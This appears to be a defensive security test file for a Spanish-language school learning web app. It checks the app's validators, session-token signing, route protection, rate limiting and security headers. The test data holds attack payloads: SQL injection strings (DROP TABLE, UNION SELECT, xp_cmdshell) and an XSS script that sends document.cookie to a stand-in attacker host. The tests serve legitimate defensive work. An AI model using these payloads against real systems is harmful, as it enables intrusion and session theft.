import assert from 'node:assert/strict';
import { registerHooks } from 'node:module';
import path from 'node:path';
import { pathToFileURL } from 'node:url';

const ROOT_DIR = process.cwd();

registerHooks({
  resolve(specifier, context, nextResolve) {
    try {
      return nextResolve(specifier, context);
    } catch (err) {
      if (specifier.startsWith('.')) {
        return nextResolve(`${specifier}.ts`, context);
      }
      if (specifier.startsWith('@/')) {
        return nextResolve(pathToFileURL(path.join(ROOT_DIR, `${specifier.slice(2)}.ts`)).href, context);
      }
      if (specifier === 'next/server') {
        return nextResolve('next/server.js', context);
      }
      throw err;
    }
  },
});

process.env.SESSION_SECRET =
  process.env.SESSION_SECRET || 'sim-test-secret-key-min-32-bytes-universo-2026';

const sqlGuard = await import('../lib/sql-guard.ts');
const serverValidation = await import('../lib/server-validation.ts');
const sessionToken = await import('../lib/session-token.ts');
const rateLimit = await import('../lib/rate-limit.ts');
const serverEnv = await import('../lib/server-env.ts');
const { proxy } = await import('../proxy.ts');
const { NextRequest } = await import('next/server');
const nextConfigModule = await import('../next.config.ts');

const nextConfig = nextConfigModule.default;

const results = [];

async function runSuite(name, fn) {
  let checks = 0;
  const count = () => {
    checks += 1;
  };
  await fn(count);
  results.push({ name, status: 'PASS', checks });
}

// ---------------------------------------------------------------------------
// Suite 1: SQL Injection (Clásica, Union, Stacked, Blind, Null-Byte, Sin FP)
// ---------------------------------------------------------------------------
await runSuite('1. SQL Injection (Clásica, Union, Stacked, Blind, Null-Byte)', async (ok) => {
  const sqliPayloads = [
    "admin' OR '1'='1",
    "admin'--",
    "'; DROP TABLE usuarios;--",
    '1 UNION SELECT id, contrasena FROM usuarios--',
    "admin' AND PG_SLEEP(5)--",
    "1; EXEC xp_cmdshell('whoami')",
    'user\u0000admin',
    "x' OR 1=1/*",
    'SELECT * FROM information_schema.tables',
  ];

  for (const payload of sqliPayloads) {
    assert.equal(
      sqlGuard.hasSqlInjectionPayload(payload),
      true,
      `Debe detectar SQLi: ${payload}`,
    );
    ok();

    const loginRes = serverValidation.validateLoginInput({
      usuario: payload,
      contrasena: 'Password123',
    });
    assert.equal(loginRes.ok, false, `Login debe rechazar SQLi: ${payload}`);
    ok();

    const regRes = serverValidation.validateRegisterInput({
      nombre: payload,
      correo: 'test@example.com',
      usuario: 'alumno_10',
      contrasena: 'Password123',
    });
    assert.equal(regRes.ok, false, `Registro debe rechazar SQLi en nombre: ${payload}`);
    ok();

    const progRes = serverValidation.validateProgressActionInput({
      userId: payload,
      nivelId: 1,
      completado: true,
      estrellas: 3,
    });
    assert.equal(progRes.ok, false, `Progreso debe rechazar SQLi en userId: ${payload}`);
    ok();

    const miniRes = serverValidation.validateMinijuegoPostInput({
      userId: payload,
      minijuegoId: 'snake',
      puntaje: 100,
    });
    assert.equal(miniRes.ok, false, `Minijuego debe rechazar SQLi en userId: ${payload}`);
    ok();
  }

  // Verificar ausencia de falsos positivos en entradas escolares válidas
  assert.equal(sqlGuard.hasSqlInjectionPayload('maria_perez'), false);
  ok();
  assert.equal(sqlGuard.hasSqlInjectionPayload('juan.12'), false);
  ok();
  assert.equal(sqlGuard.hasSqlInjectionPayload('¿Cuánto es 12 / 3?'), false);
  ok();
  assert.equal(
    serverValidation.validateLoginInput({ usuario: 'maria_perez', contrasena: 'Password123' }).ok,
    true,
  );
  ok();
  assert.equal(
    serverValidation.validateRegisterInput({
      nombre: 'María Pérez',
      correo: 'maria.perez@escuela.edu',
      usuario: 'maria_11',
      contrasena: 'Password123',
    }).ok,
    true,
  );
  ok();
});

// ---------------------------------------------------------------------------
// Suite 2: Inyección de Comodines ILIKE y Filtros PostgREST
// ---------------------------------------------------------------------------
await runSuite('2. Inyección de Comodines ILIKE y Filtros PostgREST', async (ok) => {
  const wildcardPayloads = ['ad%', '%%', '_%@gmail.com', 'admin*'];
  for (const w of wildcardPayloads) {
    assert.equal(
      serverValidation.validateLoginInput({ usuario: w, contrasena: 'Password123' }).ok,
      false,
      `Login debe bloquear wildcard/inválido: ${w}`,
    );
    ok();
  }

  assert.equal(
    serverValidation.validateRegisterInput({
      nombre: 'Alumno Prueba',
      correo: 'ad%@gmail.com',
      usuario: 'alumno12',
      contrasena: 'Password123',
    }).ok,
    false,
  );
  ok();

  assert.equal(sqlGuard.escapeSqlLikePattern('100%_test\\ok'), '100\\%\\_test\\\\ok');
  ok();

  const postgrestPayload = 'student,role.eq.admin';
  assert.equal(sqlGuard.hasPostgrestFilterInjection(postgrestPayload), true);
  ok();
  assert.equal(
    serverValidation.validateLoginInput({ usuario: postgrestPayload, contrasena: 'Password123' }).ok,
    false,
  );
  ok();
  assert.equal(
    serverValidation.validateRegisterInput({
      nombre: 'Alumno',
      correo: 'alumno@escuela.edu',
      usuario: 'user,or(id.eq.1)',
      contrasena: 'Password123',
    }).ok,
    false,
  );
  ok();

  const sanitizedTutor = serverValidation.sanitizeTutorIaBody({
    action: 'reporte-profesor',
    estudianteObjetivoId: '1,or(role.eq.admin)',
    modeloPreferido: "gemini'; DROP TABLE usuarios;--",
  });
  assert.equal(sanitizedTutor.estudianteObjetivoId, null);
  ok();
  assert.equal(sanitizedTutor.modeloPreferido, undefined);
  ok();
});

// ---------------------------------------------------------------------------
// Suite 3: Blindaje de Capa SQLite y PowerSync (sql-guard)
// ---------------------------------------------------------------------------
await runSuite('3. Blindaje de Capa SQLite y PowerSync (sql-guard)', async (ok) => {
  const allowTables = new Set(['usuarios', 'progreso_usuario']);
  assert.throws(
    () => sqlGuard.assertSafeSqlIdentifier('usuarios; DROP TABLE local_usuarios', allowTables, 'test'),
    /Identificador SQL no permitido/,
  );
  ok();

  assert.equal(sqlGuard.assertSafeSqlIdentifier('usuarios', allowTables, 'test'), 'usuarios');
  ok();

  const allowClauses = new Set(['nombre = ?', 'role = ?']);
  assert.throws(
    () => sqlGuard.assertSafeSqlUpdateClauses(["role = 'admin'"], allowClauses),
    /Cláusula UPDATE no permitida/,
  );
  ok();

  assert.throws(
    () => sqlGuard.assertParameterizedSql('SELECT * FROM local_usuarios WHERE id = ? AND role = ?', ['1']),
    /Discrepancia de parámetros SQL/,
  );
  ok();

  assert.throws(
    () => sqlGuard.assertParameterizedSql('SELECT * FROM local_usuarios; DROP TABLE local_usuarios', []),
    /comentarios o múltiples sentencias/,
  );
  ok();

  const ids = Array.from({ length: 1200 }, (_, i) => `id-${i}`);
  const built = sqlGuard.buildParameterizedInClause(ids, 500);
  assert.equal(built.params.length, 500);
  ok();
  assert.equal(built.placeholders.split(', ').length, 500);
  ok();
  assert.equal(built.placeholders.split(', ').every((p) => p === '?'), true);
  ok();
});

// ---------------------------------------------------------------------------
// Suite 4: Criptografía de Cookies de Sesión (HttpOnly + HMAC-SHA256)
// ---------------------------------------------------------------------------
await runSuite('4. Criptografía de Cookies de Sesión (HttpOnly + HMAC-SHA256)', async (ok) => {
  const secret = serverEnv.getSessionSigningSecret();
  const token = await sessionToken.signSessionToken(
    {
      sub: 'user-student-1',
      usuario: 'sofia11',
      nombre: 'Sofía',
      role: 'student',
    },
    secret,
  );

  const verified = await sessionToken.verifySessionToken(token, secret);
  assert.ok(verified);
  assert.equal(verified.role, 'student');
  ok();

  // Adulterar payload Base64 cambiando student -> admin
  const parts = token.split('.');
  const decodedJson = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
  decodedJson.role = 'admin';
  const tamperedPayload = Buffer.from(JSON.stringify(decodedJson)).toString('base64url');
  const tamperedToken = `${parts[0]}.${tamperedPayload}.${parts[2]}`;
  assert.equal(await sessionToken.verifySessionToken(tamperedToken, secret), null);
  ok();

  // Verificar con secreto falso
  assert.equal(await sessionToken.verifySessionToken(token, 'wrong-attacker-secret-32-bytes'), null);
  ok();

  // Token expirado
  const expiredPayload = Buffer.from(
    JSON.stringify({
      sub: 'user-1',
      usuario: 'sofia11',
      nombre: 'Sofía',
      role: 'student',
      iat: Date.now() - 10000,
      exp: Date.now() - 1000,
    }),
  ).toString('base64url');
  const sigKey = await crypto.subtle.importKey(
    'raw',
    new TextEncoder().encode(secret),
    { name: 'HMAC', hash: 'SHA-256' },
    false,
    ['sign'],
  );
  const expiredSig = Buffer.from(
    await crypto.subtle.sign('HMAC', sigKey, new TextEncoder().encode(`v1.${expiredPayload}`)),
  ).toString('base64url');
  assert.equal(
    await sessionToken.verifySessionToken(`v1.${expiredPayload}.${expiredSig}`, secret),
    null,
  );
  ok();

  const cookieOpts = sessionToken.buildSessionCookieOptions();
  assert.equal(cookieOpts.httpOnly, true);
  assert.equal(cookieOpts.sameSite, 'lax');
  assert.equal(cookieOpts.path, '/');
  ok();
});

// ---------------------------------------------------------------------------
// Suite 5: Protección de Rutas Privadas y Anti-Escalada en proxy.ts
// ---------------------------------------------------------------------------
await runSuite('5. Protección de Rutas Privadas y Anti-Escalada (proxy.ts)', async (ok) => {
  const secret = serverEnv.getSessionSigningSecret();
  const studentTok = await sessionToken.signSessionToken(
    { sub: 's-1', usuario: 'est1', nombre: 'Estudiante', role: 'student' },
    secret,
  );
  const tutorTok = await sessionToken.signSessionToken(
    { sub: 't-1', usuario: 'tut1', nombre: 'Tutor', role: 'tutor' },
    secret,
  );
  const adminTok = await sessionToken.signSessionToken(
    { sub: 'a-1', usuario: 'adm1', nombre: 'Admin', role: 'admin' },
    secret,
  );

  // Atacante anónimo en rutas privadas
  for (const p of ['/admin', '/asignaciones', '/maestro']) {
    const res = await proxy(new NextRequest(`https://universo.test${p}`));
    assert.equal(res.status, 307);
    assert.equal(new URL(res.headers.get('location')).searchParams.get('auth'), 'required');
    ok();
  }

  const juegoAnon = await proxy(new NextRequest('https://universo.test/juego/1/1'));
  assert.equal(juegoAnon.status, 307);
  assert.equal(new URL(juegoAnon.headers.get('location')).pathname, '/dashboard');
  ok();

  // Estudiante intentando escalar a /admin o /maestro
  for (const p of ['/admin', '/maestro']) {
    const res = await proxy(
      new NextRequest(`https://universo.test${p}`, {
        headers: { cookie: `${sessionToken.SESSION_COOKIE_NAME}=${studentTok}` },
      }),
    );
    assert.equal(res.status, 307);
    assert.equal(new URL(res.headers.get('location')).pathname, '/dashboard');
    ok();
  }

  // Tutor intentando escalar a /admin o /asignaciones
  for (const p of ['/admin', '/asignaciones']) {
    const res = await proxy(
      new NextRequest(`https://universo.test${p}`, {
        headers: { cookie: `${sessionToken.SESSION_COOKIE_NAME}=${tutorTok}` },
      }),
    );
    assert.equal(res.status, 307);
    assert.equal(new URL(res.headers.get('location')).pathname, '/maestro');
    ok();
  }

  // Admin legítimo entrando a /admin
  const adminOk = await proxy(
    new NextRequest('https://universo.test/admin', {
      headers: { cookie: `${sessionToken.SESSION_COOKIE_NAME}=${adminTok}` },
    }),
  );
  assert.equal(adminOk.status, 200);
  ok();

  // Redirección HTTP -> HTTPS en producción
  const prevNodeEnv = process.env.NODE_ENV;
  try {
    process.env.NODE_ENV = 'production';
    const httpReq = new NextRequest('https://universo.example/dashboard', {
      headers: {
        host: 'universo.example',
        'x-forwarded-proto': 'http',
      },
    });
    const httpsRedir = await proxy(httpReq);
    assert.equal(httpsRedir.status, 308);
    assert.equal(httpsRedir.headers.get('location'), 'https://universo.example/dashboard');
    ok();
  } finally {
    process.env.NODE_ENV = prevNodeEnv;
  }
});

// ---------------------------------------------------------------------------
// Suite 6: Anti-Fuerza Bruta (rate-limit.ts)
// ---------------------------------------------------------------------------
await runSuite('6. Anti-Fuerza Bruta en Login y Registro (rate-limit.ts)', async (ok) => {
  const attackerIp = '198.51.100.77';
  const targetUser = 'objetivo_seguro';

  for (let i = 0; i < 5; i++) {
    const chk = rateLimit.checkLoginRateLimit(attackerIp, targetUser);
    assert.equal(chk.allowed, true, `Intento #${i + 1} aún permitido antes del bloqueo`);
    rateLimit.recordLoginFailure(attackerIp, targetUser);
    ok();
  }

  const blockedLogin = rateLimit.checkLoginRateLimit(attackerIp, targetUser);
  assert.equal(blockedLogin.allowed, false);
  assert.ok(blockedLogin.retryAfterSeconds > 0);
  ok();

  rateLimit.resetLoginFailures(attackerIp, targetUser);

  const regIp = '198.51.100.88';
  for (let i = 0; i < 5; i++) {
    const regChk = rateLimit.consumeRegisterRateLimit(regIp);
    assert.equal(regChk.allowed, true);
    ok();
  }
  const blockedReg = rateLimit.consumeRegisterRateLimit(regIp);
  assert.equal(blockedReg.allowed, false);
  assert.ok(blockedReg.retryAfterSeconds > 0);
  ok();
});

// ---------------------------------------------------------------------------
// Suite 7: XSS, Caracteres de Control y DoS por Payload Gigante
// ---------------------------------------------------------------------------
await runSuite('7. XSS, Caracteres de Control y DoS por Payload Gigante', async (ok) => {
  const xss1 = serverValidation.stripControlAndHtml(
    "<script>fetch('https://attacker.invalid?c='+document.cookie)</script>Hola",
    100,
  );
  assert.equal(xss1.includes('<script>'), false);
  assert.equal(xss1.includes('</script>'), false);
  ok();

  const xss2 = serverValidation.stripControlAndHtml('<img src=x onerror=alert(1)>Nombre', 100);
  assert.equal(xss2, 'Nombre');
  ok();

  const ctrl = serverValidation.stripControlAndHtml('Juan\u0000\u0007\nPerez', 50);
  assert.equal(/[\u0000-\u001F\u007F]/.test(ctrl), false);
  ok();

  const hugeBody = JSON.stringify({ data: 'A'.repeat(200 * 1024) });
  const hugeReq = new Request('https://universo.test/api/auth/login', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: hugeBody,
  });
  const parsedHuge = await serverValidation.safeParseJson(hugeReq, 8192);
  assert.equal(parsedHuge.ok, false);
  if (!parsedHuge.ok) {
    assert.equal(parsedHuge.status, 413);
  }
  ok();
});

// ---------------------------------------------------------------------------
// Suite 8: Cabeceras HTTPS, HSTS, CSP y Anti-Clickjacking (next.config.ts)
// ---------------------------------------------------------------------------
await runSuite('8. Cabeceras HTTPS, HSTS, CSP y Anti-Clickjacking (next.config.ts)', async (ok) => {
  assert.equal(nextConfig.poweredByHeader, false);
  ok();

  const headerRules = await nextConfig.headers();
  assert.ok(Array.isArray(headerRules) && headerRules.length > 0);
  const map = new Map(headerRules[0].headers.map((h) => [h.key, h.value]));

  assert.ok(map.get('Strict-Transport-Security')?.includes('max-age=63072000'));
  ok();
  assert.equal(map.get('X-Frame-Options'), 'SAMEORIGIN');
  ok();
  assert.equal(map.get('X-Content-Type-Options'), 'nosniff');
  ok();
  assert.equal(map.get('Referrer-Policy'), 'strict-origin-when-cross-origin');
  ok();
  assert.ok(map.get('Permissions-Policy')?.includes('microphone=(self)'));
  ok();

  const csp = map.get('Content-Security-Policy') || '';
  assert.ok(csp.includes("frame-ancestors 'self'"));
  ok();
  assert.ok(csp.includes("object-src 'none'"));
  ok();
  assert.ok(csp.includes('https://app.supademo.com'));
  ok();
});

console.log('\n=== SIMULACIÓN DEFENSIVA DE CIBERSEGURIDAD (Universo del Conocimiento) ===');
let totalChecks = 0;
for (const r of results) {
  totalChecks += r.checks;
  console.log(`[${r.status}] ${r.name} — ${r.checks} comprobaciones superadas`);
}
console.log(`TOTAL: ${results.length}/${results.length} suites PASS (${totalChecks} ataques/controles verificados).\n`);
